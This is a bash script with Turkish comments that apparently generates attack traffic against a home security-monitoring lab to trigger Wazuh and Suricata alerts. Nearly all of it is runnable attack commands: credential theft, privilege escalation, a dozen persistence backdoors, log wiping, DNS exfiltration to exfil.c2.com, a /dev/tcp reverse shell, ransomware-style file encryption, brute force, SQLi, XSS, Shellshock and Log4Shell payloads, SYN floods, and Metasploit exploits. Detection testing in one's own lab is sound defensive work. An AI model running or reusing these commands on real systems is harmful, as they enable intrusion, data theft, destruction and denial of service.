#!/bin/bash
# =====================================================================
#  Mahir Mini-SOC - ULTRA SALDIRI (tum Wazuh + Suricata kurallari)
#  Kali'den calistir. SADECE kendi lab'inda!
# =====================================================================
META=192.168.1.152; UBU=192.168.1.151; KALI=192.168.1.122
command -v sshpass >/dev/null || sudo apt install -y sshpass hping3 nikto
timeout 500 nc -lvnp 4444 >/dev/null 2>&1 &
timeout 500 python3 -m http.server 8080 >/dev/null 2>&1 &
sleep 1

echo "##### HOST MEGA ZINCIRI #####"
sshpass -p 'CHANGE_ME_LAB_PASS' ssh -p 2222 -o StrictHostKeyChecking=no destek@$UBU 'bash -s' << 'POST'
mkdir -p ~/belgeler; for i in $(seq 1 30); do echo "veri $i" > ~/belgeler/d$i.txt; done
[ -f ~/.ssh/id_rsa ] || ssh-keygen -t rsa -N '' -f ~/.ssh/id_rsa -q; printf 'DB_PASSWORD=S3cr3t\n' > ~/.env
echo "[Cred]"; sudo /usr/bin/find /etc/hostname -exec cat /etc/shadow \; >/dev/null; cat ~/.ssh/id_rsa >/dev/null 2>&1
echo "[Lateral]"; timeout 4 ssh -o StrictHostKeyChecking=no -o ConnectTimeout=3 destek@10.10.10.30 id 2>/dev/null
echo "[Collection]"; tar -czf /tmp/calinan.tar.gz /etc/passwd ~/.env ~/belgeler 2>/dev/null
echo "[Privesc]"; sudo /usr/bin/find /etc/hostname -exec id \;; python3 -c 'import os;os.setuid(0);os.system("id")' 2>/dev/null
echo "[Persistence]"
mkdir -p ~/.ssh && echo 'ssh-rsa AAAA-X kali@c2' >> ~/.ssh/authorized_keys
echo '* * * * * root id' | sudo tee /etc/cron.d/backdoor >/dev/null
echo -e '[Service]\nExecStart=/bin/id' | sudo tee /etc/systemd/system/backdoor.service >/dev/null
echo -e '[Timer]\nOnBootSec=60' | sudo tee /etc/systemd/system/backdoor.timer >/dev/null
echo 'id #bd' >> ~/.bashrc
echo 'destek ALL=(ALL) NOPASSWD:ALL' | sudo tee /etc/sudoers.d/bd >/dev/null
sudo touch /etc/pam.d/bd-test
echo '#!/bin/bash' | sudo tee /etc/rc.local >/dev/null
echo '/tmp/evil.so' | sudo tee /etc/ld.so.preload >/dev/null
echo 'id' | sudo tee /etc/update-motd.d/99-bd >/dev/null
sudo useradd -o -u 0 -M bd2 2>/dev/null
sudo cp /bin/bash /tmp/rootbash && sudo chmod u+s /tmp/rootbash
sudo modprobe dummy 2>/dev/null; sudo rmmod dummy 2>/dev/null
echo "[Defense Evasion]"; cat /dev/null > ~/.bash_history; echo x>/tmp/s && shred -u /tmp/s
sudo /usr/bin/find /etc/hostname -exec truncate -s 0 /var/log/auth.log \;
sudo /usr/bin/find /etc/hostname -exec rm -f /var/log/syslog \;
echo "[DNS tunnel]"; for i in $(seq 1 60); do S=$(head -c40 /dev/urandom|xxd -p|tr -d '\n'); dig +short "$S.exfil.c2.com" @8.8.8.8 >/dev/null; done
echo "[Reverse shell + C2]"; timeout 3 bash -c 'bash -i >& /dev/tcp/192.168.1.122/4444 0>&1' 2>/dev/null; curl -s -A meterpreter http://192.168.1.122:8080/ >/dev/null 2>&1
echo "[Ransomware]"; cd ~/belgeler && for f in *.txt; do openssl enc -aes-256-cbc -pbkdf2 -k FIDYE -in "$f" -out "$f.locked" 2>/dev/null && rm -f "$f"; done; echo SIFRELENDI > README_FIDYE.txt
echo "HOST BITTI"
POST

echo "##### AG - SURICATA (Metasploitable) #####"
nmap -sS -T4 -p 1-1000 $META; nmap -sV --script=http-enum -p80 $META
nmap -sN -p 1-200 $META; nmap -sF -p 1-200 $META; nmap -sX -p 1-200 $META; nmap -sU -p 1-100 $META
nikto -h http://$META -maxtime 30s 2>/dev/null
for s in "ftp://$META" "ssh://$META" "telnet://$META" "mysql://$META"; do hydra -L <(printf 'root\nadmin\nmsfadmin\n') -P <(printf '123456\nmsfadmin\npassword\n') -t4 -f $s 2>/dev/null; done
curl -s -m5 "http://$META/?id=1+UNION+SELECT+user,password+FROM+users--+-" >/dev/null
curl -s -m5 "http://$META/?id=1+AND+sleep(5)+information_schema" >/dev/null
curl -s -m5 "http://$META/?q=<script>alert(document.cookie)</script>" >/dev/null
curl -s -m5 "http://$META/?page=../../../../etc/passwd" >/dev/null
curl -s -m5 "http://$META/?file=/etc/shadow" >/dev/null
curl -s -m5 "http://$META/dvwa/vulnerabilities/exec/?ip=127.0.0.1;cat%20/etc/passwd" >/dev/null
curl -s -m5 -H "User-Agent: () { :; }; /bin/cat /etc/passwd" "http://$META/cgi-bin/status" >/dev/null
curl -s -m5 -H 'X-Api: ${jndi:ldap://'"$KALI"'/a}' "http://$META/" >/dev/null
sudo timeout 4 ping -s 1000 -c 5 $META 2>/dev/null                 # ICMP tunnel
timeout 3 bash -c "echo x > /dev/tcp/$META/6667" 2>/dev/null       # IRC C2

echo "##### DoS #####"
sudo timeout 6 hping3 -S --flood -p 80 $META 2>/dev/null
sudo timeout 6 hping3 -S --flood -p 445 $UBU 2>/dev/null
sudo timeout 5 ping -f $META 2>/dev/null

echo "##### EXPLOIT (en son) #####"
msfconsole -q -x "use exploit/unix/ftp/vsftpd_234_backdoor;set RHOSTS $META;set LHOST $KALI;set ExitOnSession true;run;sleep 3;sessions -C 'id;cat /etc/shadow';exit -y" 2>/dev/null
msfconsole -q -x "use exploit/multi/samba/usermap_script;set RHOSTS $META;set LHOST $KALI;set ExitOnSession true;run;sleep 3;sessions -C 'id;uname -a';exit -y" 2>/dev/null
echo "=== ULTRA SALDIRI BITTI -> Wazuh Last 30 min + Telegram ==="
